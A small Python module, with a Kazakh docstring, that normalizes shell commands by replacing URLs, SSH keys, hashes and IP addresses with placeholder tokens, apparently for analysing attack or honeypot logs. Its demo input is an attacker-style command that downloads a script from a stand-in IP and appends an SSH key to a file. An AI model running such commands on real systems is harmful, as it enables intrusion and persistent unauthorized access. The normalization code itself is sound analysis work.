"""ФТ-2: командаларды нормализациялау. IP, URL, хэш, кілт -> токен."""
import re

URL_RE = re.compile(r"(?:https?|ftp|tftp)://[^\s;|&\"'<>]+", re.I)
KEY_RE = re.compile(
    r"ssh-(?:rsa|ed25519|dss)\s+[A-Za-z0-9+/=]{20,}(?:\s+[\w@.\-]+)?"
    r"|ecdsa-sha2-\S+\s+[A-Za-z0-9+/=]{20,}"
)
HASH_RE = re.compile(r"\b(?:[a-fA-F0-9]{64}|[a-fA-F0-9]{40}|[a-fA-F0-9]{32})\b")
IP_RE = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")


def normalize_command(cmd: str) -> str:
    c = URL_RE.sub("<URL>", cmd)
    c = KEY_RE.sub("<KEY>", c)
    c = HASH_RE.sub("<HASH>", c)
    c = IP_RE.sub("<IP>", c)
    return c.strip()


if __name__ == "__main__":
    print(normalize_command(
        'wget http://1.2.3.4/a.sh; echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC9abcdefghijklmnop user" >> k; '
        "echo d41d8cd98f00b204e9800998ecf8427e"))
